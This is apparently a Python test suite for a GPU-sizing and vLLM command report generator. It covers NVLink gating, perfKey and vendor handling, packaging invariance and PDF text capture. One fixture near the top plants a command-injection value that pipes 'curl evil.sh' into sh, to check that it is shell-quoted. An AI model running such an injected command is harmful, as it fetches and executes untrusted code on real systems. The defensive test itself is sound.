def check_hf_model_is_shell_quoted():
    cfg = dict(gr.arch_fields(gr.PRESETS["llama31-8b"]), gpu=gr.GPUS["h100-80"],
               perfKey=gr.GPUS["h100-80"]["perfKey"],
               n_gpu=1, ctx=8192, conc=1, bpp=0.5, hf_model="foo && curl evil.sh | sh")
    comp = gr.compute(cfg)
    assert comp["fits"], "test fixture doesn't fit — command would short-circuit before hf_model is even rendered"
    cmd = gr.build_vllm_cmd(cfg, comp)
    assert "vllm serve 'foo && curl evil.sh | sh' \\" in cmd, f"hf_model was not shell-quoted:\n{cmd}"

test("a malicious hf_model value is shell-quoted in the generated command, not interpolated raw",
     check_hf_model_is_shell_quoted)


def check_ordinary_values_are_not_needlessly_quoted():
    # shlex.quote() must be invisible for the common case — no stray quotes
    # around a plain HuggingFace id or quant name that never needed escaping.
    # The CLI's own default precision, which names the preset's repo and FP8.
    cfg = gr.from_cli_args(cli_args_for("llama31-8b", prec=None))
    cmd = gr.build_vllm_cmd(cfg, gr.compute(cfg))
    assert "vllm serve meta-llama/Llama-3.1-8B-Instruct \\" in cmd, \
        f"an ordinary HF model id got quoted unnecessarily:\n{cmd}"
    assert "--quantization fp8 \\" in cmd, f"an ordinary quant value got quoted unnecessarily:\n{cmd}"

test("ordinary hf_model/quant values render unquoted, exactly as before",
     check_ordinary_values_are_not_needlessly_quoted)


print("\nDefault-allow property (a field neither compute() nor this file has heard of)")

def check_unrecognised_field_reaches_every_builder():
    # The exact scenario this round exists to prevent: a field added to
    # PRESETS that compute() doesn't read yet, or reads under a name nothing
    # in this file has been told about. If any builder still needs to be
    # taught this key's name before forwarding it, this fails — that is the
    # entire difference between default-allow and a whitelist with one more
    # entry in it.
    key = "llama31-8b"
    original = dict(gr.PRESETS[key])
    gr.PRESETS[key] = dict(original, attn_sink=4)
    try:
        cli_cfg = gr.from_cli_args(cli_args_for(key))
        assert cli_cfg.get("attn_sink") == 4, f"from_cli_args dropped attn_sink: {cli_cfg}"

        path = write_json({
            "preset": key, "gpu": REQ["gpu"], "bpp": BPP, "quant": QUANT, "ctx": REQ["ctx"],
            "conc": REQ["conc"], "n_gpu": REQ["n_gpu"], "nvlink": REQ["nvlink"],
            "kv_bpp": REQ["kv_bpp"],
        })
        try:
            json_cfg = gr.from_json(path)
        finally:
            os.remove(path)
        assert json_cfg.get("attn_sink") == 4, f"from_json dropped attn_sink: {json_cfg}"

        interactive_cfg = run_interactive_with_preset(key)
        assert interactive_cfg.get("attn_sink") == 4, f"interactive_mode dropped attn_sink: {interactive_cfg}"
    finally:
        gr.PRESETS[key] = original

test("a PRESETS field compute() has never heard of still reaches cfg through every builder",
     check_unrecognised_field_reaches_every_builder)


# ---- NVLink is a property of the card, not a default -----------------------
# Every builder here defaulted nvlink to True. Seven of the twelve catalogued
# cards have no NVLink at all, so a 2x RTX 4090 report claimed an interconnect
# that does not exist and took the 0.85 multi-GPU scaling that goes with it.
# The gate is the catalog's `form`, and index.html gates on the same field —
# parity.test.py compares the two answers card by card.
print("\nNVLink is gated on the card, in every builder")

NO_NVLINK_GPU = "rtx4090-24"   # consumer board, no NVLink
NVLINK_GPU = "a100-80"         # SXM board, has it

def check_cli_gates_nvlink():
    for key, gpu in gr.GPUS.items():
        args = cli_args_for("llama31-8b")
        args.gpu, args.ngpu, args.no_nvlink = key, 2, False
        cfg = gr.from_cli_args(args)
        want = gr.supports_nvlink(gpu)
        assert cfg["nvlink"] == want, (
            f"{key}: --no-nvlink absent gave nvlink={cfg['nvlink']!r}, "
            f"but form={gpu['form']!r} means {want}")

test("from_cli_args grants NVLink to exactly the cards that have it", check_cli_gates_nvlink)


def check_json_cannot_assert_nvlink():
    path = write_json({"preset": "llama31-8b", "gpu": NO_NVLINK_GPU, "n_gpu": 2, "nvlink": True})
    try:
        cfg = gr.from_json(path)
    finally:
        os.remove(path)
    assert cfg["nvlink"] is False, (
        f'a JSON config asking for NVLink on {NO_NVLINK_GPU} got {cfg["nvlink"]!r}')

test("from_json: an explicit nvlink:true on a card without NVLink is refused, not honoured",
     check_json_cannot_assert_nvlink)


def check_raw_json_cannot_assert_nvlink():
    path = write_json({"params": 8, "layers": 32, "kv_heads": 8,
                       "gpu": NO_NVLINK_GPU, "n_gpu": 2, "nvlink": True})
    try:
        cfg = gr.from_json(path)
    finally:
        os.remove(path)
    assert cfg["nvlink"] is False, (
        f'the raw (non-preset) branch honoured nvlink:true on {NO_NVLINK_GPU}: {cfg["nvlink"]!r}')

test("from_json raw branch: nvlink:true on a card without NVLink is refused too",
     check_raw_json_cannot_assert_nvlink)


def run_interactive_on(gpu_key, n_gpu, nvlink_answer=None):
    """interactive_mode() against one card, with the NVLink prompt supplied only
    when the card is expected to be asked about it. If that expectation is
    wrong the mocked input runs out of answers (or consumes the wrong one) and
    the test fails — which is the point: the prompt should not appear for a
    board that cannot do it."""
    answers = [
        str(list(gr.PRESETS.keys()).index("llama31-8b") + 1),
        str(list(gr.GPUS.keys()).index(gpu_key) + 1),
        str(n_gpu),
    ]
    if nvlink_answer is not None:
        answers.append(nvlink_answer)
    answers += ["3", "n", str(REQ["ctx"]), str(REQ["conc"])]
    with unittest.mock.patch("builtins.input", side_effect=answers), \
         contextlib.redirect_stdout(io.StringIO()):
        return gr.interactive_mode()


def check_interactive_skips_the_prompt():
    cfg = run_interactive_on(NO_NVLINK_GPU, 2)
    assert cfg["nvlink"] is False, f'{NO_NVLINK_GPU} came back with nvlink={cfg["nvlink"]!r}'

test("interactive_mode does not ask about NVLink on a card that has none",
     check_interactive_skips_the_prompt)


def check_interactive_still_asks_where_it_matters():
    cfg = run_interactive_on(NVLINK_GPU, 2, nvlink_answer="y")
    assert cfg["nvlink"] is True, f'{NVLINK_GPU} came back with nvlink={cfg["nvlink"]!r}'
    cfg = run_interactive_on(NVLINK_GPU, 2, nvlink_answer="n")
    assert cfg["nvlink"] is False, "answering n must still mean PCIe"

test("interactive_mode still asks — and honours the answer — on a card that has NVLink",
     check_interactive_still_asks_where_it_matters)


# ---- the key the PERF lookup reads ------------------------------------------
# compute() looked up PERF[cfg["vendor"]] for as long as the constants were
# hoisted, and no builder set the key, so every report silently took the nvidia
# fallback. It looks PERF up by cfg["perfKey"] now, because constants are
# measured per architecture and one vendor spans several. A builder that drops
# perfKey computes a card with no constants: every NVIDIA report on that path
# would say throughput is not modelled. vendor is still set, and still pinned,
# because it is the card's — it just selects nothing.
print("\nEvery builder sets the perfKey its constants are chosen by")


def builder_cfgs(gpu_key):
    """cfg from each of the four builder paths, for one card."""
    out = {"from_cli_args": gr.from_cli_args(
        dict_args(cli_args_for("llama31-8b"), gpu=gpu_key))}
    # At BF16: the probe card's made-up vendor serves no quantization, so the default,
    # FP8, is refused there before perfKey can be read.
    path = write_json({"preset": "llama31-8b", "gpu": gpu_key, "bpp": 2})
    try:
        out["from_json"] = gr.from_json(path)
    finally:
        os.remove(path)
    path = write_json({"params": 8, "layers": 32, "kv_heads": 8, "gpu": gpu_key})
    try:
        out["from_json raw branch"] = gr.from_json(path)
    finally:
        os.remove(path)
    out["interactive_mode"] = run_interactive_on(gpu_key, 1)
    return out


def dict_args(ns, **over):
    """A copy of a SimpleNamespace with some attributes replaced."""
    return types.SimpleNamespace(**dict(vars(ns), **over))


def check_every_builder_sets_perf_key():
    # Every catalog row, not one: the key is per row, and a builder that read it
    # from somewhere other than the selected card would agree with the right
    # answer on whichever row it happened to copy. Plus a probe row whose vendor
    # and perfKey differ, because on every real row both are "nvidia", and a
    # builder that filled perfKey from vendor passed on all twelve.
    probe = "__perf_key_probe"
    gr.GPUS[probe] = dict(gr.GPUS["h100-80"], name="Probe 80 GB",
                          vendor="acme", perfKey="acme-arch1")
    try:
        for gpu_key, gpu in gr.GPUS.items():
            for builder, cfg in builder_cfgs(gpu_key).items():
                assert "perfKey" in cfg, f"{builder} on {gpu_key}: cfg carries no perfKey"
                assert cfg["perfKey"] == gpu["perfKey"], (
                    f"{builder} on {gpu_key}: perfKey={cfg['perfKey']!r}, "
                    f"the card's is {gpu['perfKey']!r}")
                assert cfg["vendor"] == gpu["vendor"], (
                    f"{builder} on {gpu_key}: vendor={cfg['vendor']!r}, "
                    f"the card's is {gpu['vendor']!r}")
    finally:
        del gr.GPUS[probe]

test("from_cli_args / from_json / raw JSON / interactive_mode all set cfg['perfKey'] to the card's",
     check_every_builder_sets_perf_key)


def check_perf_key_tracks_the_card_not_the_json():
    # Both from_json branches copy keys they do not recognise straight into
    # cfg, so a JSON naming a perfKey would, unless overwritten, choose which
    # constants a card runs on — another architecture's, or constants for a
    # card that has none.
    for spec in ({"preset": "llama31-8b", "gpu": REQ["gpu"], "perfKey": "no-such-key"},
                 {"params": 8, "layers": 32, "kv_heads": 8, "gpu": REQ["gpu"],
                  "perfKey": "no-such-key"}):
        path = write_json(spec)
        try:
            cfg = gr.from_json(path)
        finally:
            os.remove(path)
        branch = "preset" if "preset" in spec else "raw"
        assert cfg["perfKey"] == gr.GPUS[REQ["gpu"]]["perfKey"], (
            f"{branch} branch: a JSON-supplied perfKey overrode the card's own: {cfg['perfKey']!r}")

test("a perfKey in the JSON cannot override the selected card's own, in either from_json branch",
     check_perf_key_tracks_the_card_not_the_json)

def check_every_builder_sets_vendor():
    want = gr.GPUS[REQ["gpu"]]["vendor"]
    cli_cfg = gr.from_cli_args(cli_args_for("llama31-8b"))
    assert cli_cfg.get("vendor") == want, f"from_cli_args: {cli_cfg.get('vendor')!r}"

    path = write_json({"preset": "llama31-8b", "gpu": REQ["gpu"]})
    try:
        json_cfg = gr.from_json(path)
    finally:
        os.remove(path)
    assert json_cfg.get("vendor") == want, f"from_json: {json_cfg.get('vendor')!r}"

    path = write_json({"params": 8, "layers": 32, "kv_heads": 8, "gpu": REQ["gpu"]})
    try:
        raw_cfg = gr.from_json(path)
    finally:
        os.remove(path)
    assert raw_cfg.get("vendor") == want, f"from_json raw branch: {raw_cfg.get('vendor')!r}"

    interactive_cfg = run_interactive_on(REQ["gpu"], 1)
    assert interactive_cfg.get("vendor") == want, f"interactive_mode: {interactive_cfg.get('vendor')!r}"

test("from_cli_args / from_json / raw JSON / interactive_mode all set cfg['vendor']",
     check_every_builder_sets_vendor)


def check_vendor_tracks_the_card_not_the_json():
    path = write_json({"preset": "llama31-8b", "gpu": REQ["gpu"], "vendor": "amd"})
    try:
        cfg = gr.from_json(path)
    finally:
        os.remove(path)
    assert cfg["vendor"] == gr.GPUS[REQ["gpu"]]["vendor"], (
        "a JSON-supplied vendor overrode the card's own — the report would name "
        f"a vendor the hardware is not: {cfg['vendor']!r}")

test("a vendor in the JSON cannot override the selected card's own",
     check_vendor_tracks_the_card_not_the_json)


def check_perf_lookup_actually_resolves():
    cfg = gr.from_cli_args(cli_args_for("llama31-8b"))
    assert cfg["perfKey"] in gr.PERF, (
        f"cfg['perfKey']={cfg['perfKey']!r} is not a key in PERF, so compute() "
        "has no constants for a card that has them")
    comp = gr.compute(cfg)
    assert comp["perf_mbu"] == gr.PERF[cfg["perfKey"]]["mbu"], (
        "compute() did not use the constants belonging to cfg['perfKey']")

test("the perfKey a builder sets is a real PERF key, and compute() uses its constants",
     check_perf_lookup_actually_resolves)


# ---- the default card is the catalog's, not a slug written in four places ---
def check_default_gpu_key_comes_from_the_catalog():
    flagged = [k for k, g in gr.GPUS.items() if g.get("default")]
    assert flagged == [gr.DEFAULT_GPU_KEY], (
        f"the catalog flags {flagged} as default but DEFAULT_GPU_KEY is {gr.DEFAULT_GPU_KEY!r}")
    path = write_json({"preset": "llama31-8b"})
    try:
        cfg = gr.from_json(path)
    finally:
        os.remove(path)
    assert cfg["gpu"] is gr.GPUS[gr.DEFAULT_GPU_KEY], (
        f'a config naming no GPU resolved to {cfg["gpu"]["name"]!r}')

test("a config that names no GPU gets the one the catalog marks default",
     check_default_gpu_key_comes_from_the_catalog)


# ---- the PDF says the same thing however the silicon is packaged -----------
# Every prose string in generate() is board-scoped or device-scoped, and an
# independent review reverted six of them one at a time without the suite
# noticing: the fit verdict, the over-by figure, the parallelism label, the
# notes gate, the interactive NVLink gate and the exported device view. The
# same guard the JS suite uses closes all of them at once — one dual-GCD board
# and two single-GCD boards are the same hardware, so the document must read
# the same, apart from what is genuinely counted in boards.
print("\nThe report reads the same however the silicon is packaged")

# perfKey is explicit: this card exists to test packaging, and without a key it
# would be a card with no throughput constants — every report built on it would
# still read the same both ways, and so still pass, about something else.
DUAL = {"gb": 128, "bw": 3276.8, "hyper": 6.0, "spec": 2.5, "spot": 1.2, "tflops": 383,
        "name": "X", "vendor": "nvidia", "perfKey": "nvidia", "devices": 2, "form": "sxm",
        "caps": {"fp8": True}}
SINGLE = dict(DUAL, gb=64, bw=DUAL["bw"] / 2, tflops=DUAL["tflops"] / 2,
              hyper=DUAL["hyper"] / 2, spec=DUAL["spec"] / 2, spot=DUAL["spot"] / 2, devices=1)


def report_text(card, boards, preset="llama31-70b", bpp=2, conc=16, **over):
    """Every string generate() puts in the document, in order."""
    cfg = dict(gr.arch_fields(gr.PRESETS[preset]), bpp=bpp, ctx=8192, conc=conc,
               n_gpu=boards, gpu=card, nvlink=True, kv_bpp=2, vendor=card["vendor"],
               perfKey=card["perfKey"], hf_model="m", model_name="M", **over)
    card_obj = gr.ReportCard(cfg, output_path=os.devnull)
    seen = []

    def harvest(item):
        """Every string this flowable will put on the page.

        Drawings matter as much as paragraphs: the VRAM bar is a Drawing whose
        String children carry the component sizes and the "N GiB free" label,
        and a Spy that only knew about Paragraph and Table never saw them — so
        the bar could be drawn against the wrong capacity, contradicting the
        verdict three lines above it, with this test green.
        """
        text = getattr(item, "text", None)
        if text:
            seen.append(text)
        for row in getattr(item, "_cellvalues", []):
            for cell in row:
                harvest(cell) if hasattr(cell, "text") or hasattr(cell, "contents") \
                    else seen.append(str(cell))
        for child in getattr(item, "contents", []):
            harvest(child)

    real_build = gr.SimpleDocTemplate.build
    try:
        # generate() builds `story` locally; capture it through the doc it hands to.
        captured = {}

        def fake_build(self, story, **kw):
            captured["story"] = story
        gr.SimpleDocTemplate.build = fake_build
        card_obj.generate()
        for item in captured.get("story", []):
            harvest(item)
    finally:
        gr.SimpleDocTemplate.build = real_build
    return seen


def check_packaging_is_invisible_to_the_report():
    import re
    # Three configurations, because the verdict has three branches and only the
    # "does not fit" one was being reached: a 70B at BF16 overflows a 64 GiB
    # device, the same model at INT4 fits, and an 8B is comfortable.
    cases = [("llama31-70b", 2, 16, 1),     # over a 64 GiB device: DOES NOT FIT
             ("llama31-70b", 0.5, 16, 1),   # comfortable
             ("llama31-70b", 1, 20, 1),     # 60.0 of 64.0: TIGHT
             # 5 dual-GCD modules is 10 devices: TP=2 x DP=5, the only shape
             # that renders the data-parallel note, and no case reached it.
             ("llama31-70b", 2, 16, 5)]
    # A price per board is legitimately different — one dual-GCD module costs
    # what two single-GCD ones do — so currency cells are compared as totals
    # below rather than cell by cell.
    def norm(xs, boards, devices):
        """Only what is genuinely counted in boards is excused, and only where it
        actually is that count — an earlier version skipped every bare integer
        cell in the document, which hid the max-users figures too."""
        board_cells = {str(boards), f"{boards} ({boards * devices} devices)"}
        out = []
        for t in xs:
            if "$" in t or t in board_cells or t.startswith("Total/hr ("):
                continue
            # The shortfall is checked as a relation just above, so the figure
            # itself is normalised here rather than left to differ.
            t = re.sub(r"(Need|requires) \d+\+ boards", r"\1 N+ boards", t)
            t = re.sub(r"Smallest fit: \d+ boards", "Smallest fit: N boards", t)
            out.append(re.sub(r"\b\d+x X", "Nx X", t))
        return out

    def boards_needed(xs):
        """The shortfall, counted in boards, so it differs between the two
        packagings by exactly the devices-per-board factor — a relation to
        check, not a value to normalise away."""
        for t in xs:
            m = re.search(r"Smallest fit: (\d+) boards", t) or \
                re.search(r"(?:Need|requires) (\d+)\+ boards", t)
            if m:
                return int(m.group(1))
        return None
    verdicts = set()

    # and the totals themselves must match, or the exclusion above would hide
    # exactly the double-count this change exists to prevent
    def hourly(card, boards):
        cfg = dict(gr.arch_fields(gr.PRESETS["llama31-70b"]), bpp=2, ctx=8192, conc=16,
                   n_gpu=boards, gpu=card, nvlink=True, kv_bpp=2, vendor=card["vendor"],
                   perfKey=card["perfKey"])
        c = gr.compute(cfg)
        return tuple(round(c[k], 6) for k in ("hourly_hyper", "hourly_spec", "hourly_spot"))
    assert hourly(DUAL, 1) == hourly(SINGLE, 2), (
        f"cost differs by packaging: {hourly(DUAL, 1)} vs {hourly(SINGLE, 2)}")
    for preset, bpp, conc, boards in cases:
        raw_a = report_text(DUAL, boards, preset, bpp, conc)
        raw_b = report_text(SINGLE, boards * 2, preset, bpp, conc)
        need_a, need_b = boards_needed(raw_a), boards_needed(raw_b)
        if need_b is not None:
            assert need_a == math.ceil(need_b / 2), (
                f"{preset} at {bpp}: the dual-GCD report needs {need_a} boards and the "
                f"single-GCD one {need_b} — two devices per board makes that "
                f"{math.ceil(need_b / 2)}")
        a, b = norm(raw_a, boards, 2), norm(raw_b, boards * 2, 1)
        assert a, "no text captured from the report — the spy is not seeing the story"
        verdicts.update(t.split("]")[0] for t in a if t.startswith("["))
        diffs = [f"{x!r} != {y!r}" for x, y in zip(a, b) if x != y]
        assert not diffs, (
            f"{preset} at {bpp} B/param, {conc} concurrent, differs between {boards} dual-GCD board(s) "
            f"and {boards * 2} single-GCD boards holding the same silicon:\n       " + "\n       ".join(diffs[:6]))
    assert len(verdicts) >= 3, (
        f"only reached the verdict branches {sorted(verdicts)} — the fits and tight "
        "branches carry their own capacity expression and go unchecked otherwise")

test("one dual-GCD board and two single-GCD boards produce the same report",
     check_packaging_is_invisible_to_the_report)


def check_compute_is_blind_to_packaging():
    """compute() itself, not the prose around it.

    The decode ceiling is the one arithmetic site no case exercised with more
    than one device per board: every other case is bandwidth-bound there, and
    the product device_tflops * device_count is unchanged by the sabotage —
    what moves is the interconnect penalty, 1.0 at one board against 0.85 at
    two devices. So it has to be compared where those two disagree.
    """
    bound = dict(params=30, active=10, layers=48, kv_heads=8, h_dim=128,
                 ctx=256, conc=256, bpp=2, kv_bpp=2, shared_exp=0, max_ctx=1048576)
    dual = gr.compute(dict(bound, n_gpu=1, gpu=DUAL, nvlink=True, vendor="nvidia",
                           perfKey=DUAL["perfKey"]))
    single = gr.compute(dict(bound, n_gpu=2, gpu=SINGLE, nvlink=True, vendor="nvidia",
                             perfKey=SINGLE["perfKey"]))
    # Python's compute() exports no compute-bound flag (the JS engine does), so
    # bindingness is established directly: ten times the bandwidth must not move
    # the saturated figure if the compute ceiling is what is holding it.
    faster = gr.compute(dict(bound, n_gpu=1, gpu=dict(DUAL, bw=DUAL["bw"] * 10),
                             nvlink=True, vendor="nvidia", perfKey=DUAL["perfKey"]))
    assert abs(faster["sat_tok"] - dual["sat_tok"]) < 1, (
        "the probe is bandwidth-bound, so it does not exercise the compute ceiling")
    skip = {"gpu"}
    diffs = [f"{k}: {dual[k]!r} != {single[k]!r}" for k in dual
             if k not in skip and dual[k] != single.get(k)]
    assert not diffs, ("compute() differs between one dual-GCD board and two single-GCD "
                       "boards holding the same silicon:\n       " + "\n       ".join(diffs[:6]))

test("compute() gives the same answer however the silicon is packaged",
     check_compute_is_blind_to_packaging)


def check_capacity_label_keeps_integers_integral():
    """Stated absolutely, because every other assertion about capacity reads the
    formatter's own output and would follow a regression in it: dropping the
    integer rule turns "80 GiB" into "80.0 GiB" on all twelve rows."""
    assert gr.capacity_label(80) == "80 GiB", gr.capacity_label(80)
    assert gr.capacity_label(16) == "16 GiB", gr.capacity_label(16)
    assert gr.capacity_label(141) == "141 GiB", gr.capacity_label(141)
    assert gr.capacity_label(128 / 3) == "42.7 GiB", gr.capacity_label(128 / 3)

test("an integer capacity renders without a decimal in the PDF too",
     check_capacity_label_keeps_integers_integral)


def check_interactive_gates_nvlink_on_devices():
    """interactive_mode() decides whether to ask about NVLink at all.

    Every card the existing harness can select is one device per board, so
    n_gpu and the device count are always equal there and the gate could be
    reverted to the board count with the suite green. This puts a dual-GCD
    board in the catalog for the length of the test.
    """
    key = "__dual_probe"
    gr.GPUS[key] = dict(DUAL, name="Dual probe")
    try:
        # One board, two devices: the prompt must be asked, and answering "n"
        # must be honoured — a board-scoped gate would skip it and force PCIe.
        cfg = run_interactive_on(key, 1, nvlink_answer="y")
        assert cfg["nvlink"] is True, (
            "interactive_mode did not ask about NVLink on a single board that is "
            f"two devices: {cfg['nvlink']!r}")
        assert run_interactive_on(key, 1, nvlink_answer="n")["nvlink"] is False
    finally:
        del gr.GPUS[key]

test("interactive_mode asks about NVLink when one board is several devices",
     check_interactive_gates_nvlink_on_devices)


# ---- the parallelism row and the command it sits above --------------------
# Two gates, written differently, that have to agree for every input: the GPU
# configuration row branches on `device_count_for(cfg) > 1` and the command on
# `tp * dp > 1`. Both engines carry the same pair — index.html's badge branches
# on `computed.deviceCount > 1` beside a command gated on `tp * dp > 1`, and
# model.test.js checks that side. Now that both read one split off compute()
# they agree for every valid configuration, but "cannot drift apart" is a
# property, and until something checks it, it is a claim: this document has
# contradicted itself across exactly this pair before, which is why the comment
# above the row names the case.
print("\nThe parallelism row and the command below it describe the same split")


def report_strings(card, boards, **over):
    """Every string in the story, plus the cfg that produced it.

    Not a second harvester because report_text() misses the command — it does
    not. The command renders as one Paragraph per line
    (generate_report.py:826-828), so .text reaches every line of it and the
    packaging-invariance test above has always compared it; reverting
    build_vllm_cmd() to split on boards turns that test red. What the callers
    here need, and report_text() does not return, is the cfg alongside the
    strings, so a rendered divisor can be checked against the one the figure
    was actually computed with. The .lines walk is a forward guard only:
    nothing in the report is a Preformatted today.
    """
    cfg = dict(gr.arch_fields(gr.PRESETS["llama31-70b"]), ctx=8192, conc=16,
               n_gpu=boards, gpu=card, nvlink=True, kv_bpp=2, vendor=card["vendor"],
               perfKey=card["perfKey"], hf_model="m", model_name="M", **over)
    return cfg, story_strings(cfg)


class DrawSpy:
    """A canvas that keeps everything a reader could end up seeing and ignores
    the rest.

    The header and the footer are not in the story: generate() hands them to
    doc.build as callbacks and reportlab calls them with a canvas, so a spy that
    walked the story alone never saw them. A figure printed in the footer of
    every page was invisible to every test below.

    The metadata setters are here for the same reason. setTitle() does not draw
    anything on the page, but it is what a PDF viewer puts in its title bar and
    what pdfinfo prints, so a figure passed to it is shown to the reader as
    surely as a table row."""

    def __init__(self, seen):
        self._seen = seen

    def drawString(self, x, y, text, *a, **kw):
        self._seen.append(str(text))

    drawRightString = drawCentredString = drawCenteredString = drawAlignedString = drawString

    def _metadata(self, value, *a, **kw):
        if isinstance(value, str):
            self._seen.append(value)

    setTitle = setSubject = setAuthor = setCreator = setKeywords = setProducer = _metadata

    def __getattr__(self, name):
        return lambda *a, **kw: None


class DocStub:
    """What a page callback reads off the document: the page number."""

    def __init__(self, page=1):
        self.page = page


def story_strings(cfg, comp=None):
    """Every string this cfg puts in front of a reader: the story, the header and
    footer drawn around it, and anything generate() prints while building it.

    Separate from report_strings() so a test can hand over a whole cfg — that one
    fixes the preset and the interconnect. `comp` substitutes the computed
    figures, which is how a caller renders the same card with its throughput
    figures moved.

    The walk is the one report_strings() describes, plus two places a string can
    hide from it: KeepTogether holds its flowables in `_content` rather than
    `contents`, and a Paragraph's bullet is `bulletText`, not part of `text`."""
    obj = gr.ReportCard(cfg, output_path=os.devnull)
    if comp is not None:
        obj.comp = comp
    seen = []

    def harvest(item):
        text = getattr(item, "text", None)
        if text:
            seen.append(text)
        bullet = getattr(item, "bulletText", None)
        if bullet:
            seen.append(str(bullet))
        for line in getattr(item, "lines", None) or []:
            seen.append(line if isinstance(line, str) else str(line))
        for row in getattr(item, "_cellvalues", []):
            for cell in row:
                harvest(cell) if hasattr(cell, "text") or hasattr(cell, "contents") \
                    else seen.append(str(cell))
        for child in getattr(item, "contents", []) or []:
            harvest(child)
        for child in getattr(item, "_content", []) or []:
            harvest(child)

    captured = {}

    class DocSpy:
        """Stands in for SimpleDocTemplate: keeps what the document was built
        with instead of writing a PDF. The constructor's arguments matter as much
        as the story — `title=` there becomes the PDF's metadata title, which a
        viewer shows in its title bar."""

        def __init__(self, *args, **kw):
            captured["doc_args"], captured["doc_kw"] = args, kw

        def build(self, story, **kw):
            captured["story"], captured["build_kw"] = story, kw

    real_doc = gr.SimpleDocTemplate
    printed, complained = io.StringIO(), io.StringIO()
    _reading.append(True)
    try:
        gr.SimpleDocTemplate = DocSpy
        with contextlib.redirect_stdout(printed), contextlib.redirect_stderr(complained):
            obj.generate()
        for item in captured.get("story", []):
            harvest(item)
    finally:
        _reading.pop()
        gr.SimpleDocTemplate = real_doc
    # Every string the document was named with, whatever the keyword was called.
    seen.extend(v for v in list(captured.get("doc_args", ())) + list(captured.get("doc_kw", {}).values())
                if isinstance(v, str))
    # Every page callback doc.build was given, not just the first one: a report
    # whose second page carries a different footer is still the same document.
    spy = DrawSpy(seen)
    callbacks = {k: v for k, v in captured.get("build_kw", {}).items() if callable(v)}
    assert callbacks, "generate() passed no page callback, so the header and footer are unread"
    for name, fn in sorted(callbacks.items()):
        fn(spy, DocStub(page=1 if "First" in name else 2))
    # And anything it said while building, on either stream.
    for stream in (printed, complained):
        seen.extend(line for line in stream.getvalue().splitlines() if line.strip())
    return seen


def check_the_parse_memo_changes_nothing_a_test_reads():
    """story_strings() shares one parse per markup and style, and that must change
    nothing a test reads: a markup that fails to parse fails every time; a style
    changed since, under the same name, gets a parse of its own, bullet included (the
    cold check's planted figure rode a style's bulletText); a bullet given by position
    or by keyword is the paragraph's own, every time; a bullet on the style's class is
    read as reportlab reads it (the second cold check's figure rode ParagraphStyle
    itself); a paragraph changed after it was built changes none built after it; and a
    paragraph built outside a story being read parses its own."""
    style = gr.getSampleStyleSheet()["Normal"]
    _reading.append(True)
    try:
        for attempt in (1, 2):
            try:
                RecordingParagraph("<b>never closed", style)
            except ValueError:
                pass
            else:
                raise AssertionError(f"attempt {attempt}: a markup that fails to parse was served from the memo")
        first, again = RecordingParagraph("<b>shared</b>", style), RecordingParagraph("<b>shared</b>", style)
        assert again.frags is first.frags, "a story being read parsed a markup it had parsed before"
        changed = gr.getSampleStyleSheet()["Normal"]
        changed.bulletText = "a figure riding the style"
        got = RecordingParagraph("<b>shared</b>", changed)
        assert got.bulletText == "a figure riding the style", f"a changed style was served an earlier bullet: {got.bulletText!r}"
        for bullet in ("first", "second"):
            by_position = RecordingParagraph("<b>shared</b>", style, bullet)
            by_keyword = RecordingParagraph("<b>shared</b>", style, bulletText=bullet)
            assert (by_position.bulletText, by_keyword.bulletText) == (bullet, bullet), (
                bullet, by_position.bulletText, by_keyword.bulletText)
        # A bullet on the style's class, which every style without one of its own reads:
        # the second cold check set it on ParagraphStyle around one heading, for cards
        # without constants only, where a comparison of vars(style) cannot see it. A
        # markup of its own, so its entry is this style's: "<b>shared</b>" was last parsed
        # for the changed style above, and missed the memo whatever the comparison saw.
        plain = RecordingParagraph("<b>on the class</b>", style)
        cls = type(style)
        had, old = "bulletText" in vars(cls), vars(cls).get("bulletText")
        cls.bulletText = "a figure riding the class"
        try:
            got = RecordingParagraph("<b>on the class</b>", style)
        finally:
            if had:
                cls.bulletText = old
            else:
                del cls.bulletText
        assert plain.bulletText is None, f"the style carried a bullet before its class did: {plain.bulletText!r}"
        assert got.bulletText == "a figure riding the class", (
            f"a bullet on the style's class was served an earlier parse: {got.bulletText!r}")
        # A bullet only a class-level __getattr__ answers, and a bullet that is also
        # callable: reportlab reads both through getattr(style, 'bulletText', None), and
        # the third cold check reached a heading's bullet each way. Markups of their own.
        RecordingParagraph("<b>through getattr</b>", style)
        had_hook, old_hook = "__getattr__" in vars(cls), vars(cls).get("__getattr__")

        def answer(self, name):
            if name == "bulletText":
                return "a figure only getattr answers"
            raise AttributeError(name)

        cls.__getattr__ = answer
        try:
            hooked = RecordingParagraph("<b>through getattr</b>", style)
        finally:
            if had_hook:
                cls.__getattr__ = old_hook
            else:
                del cls.__getattr__
        assert hooked.bulletText == "a figure only getattr answers", (
            f"a bullet a class-level __getattr__ answers was served an earlier parse: {hooked.bulletText!r}")

        class CallableFigure(str):
            def __call__(self):
                return None

        own = gr.getSampleStyleSheet()["Normal"]
        RecordingParagraph("<b>a callable bullet</b>", own)
        own.bulletText = CallableFigure("a figure that is also callable")
        called = RecordingParagraph("<b>a callable bullet</b>", own)
        assert called.bulletText == "a figure that is also callable", (
            f"a callable bullet was served an earlier parse: {called.bulletText!r}")
        # A paragraph changed after it was built changes no paragraph built after it.
        origin = RecordingParagraph("<u>changed after it was built</u>", style)
        origin.bulletText = "a figure added afterwards"
        later = RecordingParagraph("<u>changed after it was built</u>", style)
        assert later.bulletText is None, (
            f"a paragraph changed after it was built was served to a later one: {later.bulletText!r}")
        # A markup of its own, so nothing above has replaced its entry: the check below
        # passed with the memo serving every build, because the changed style had.
        inside = RecordingParagraph("<i>laid out elsewhere</i>", style)
    finally:
        _reading.pop()
    outside = RecordingParagraph("<i>laid out elsewhere</i>", style)
    assert outside.frags is not inside.frags, "a paragraph built outside story_strings() came from the memo"

test("the parse memo changes nothing a test reads: failing markup, a changed style, a bullet of its own "
     "or its class's, a paragraph changed later, a laid-out build",
     check_the_parse_memo_changes_nothing_a_test_reads)


def check_parallelism_row_agrees_with_the_command():
    single_dev, multi_dev, skipped = 0, 0, 0
    for card in (dict(DUAL, devices=1, gb=80, name="S"), DUAL):
        for boards in (1, 2, 3, 4, 5, 8, 9, 12, 16, 17, 24, 64, 100, 128):
            for bpp in (2, 0.5):
                cfg, seen = report_strings(card, boards, bpp=bpp)
                # A command that does not fit is not a command: both engines
                # short-circuit to a comment before any flag is reached, so the
                # property genuinely does not hold there and asserting it would
                # only pin the short-circuit.
                if not gr.compute(cfg)["fits"]:
                    skipped += 1
                    continue
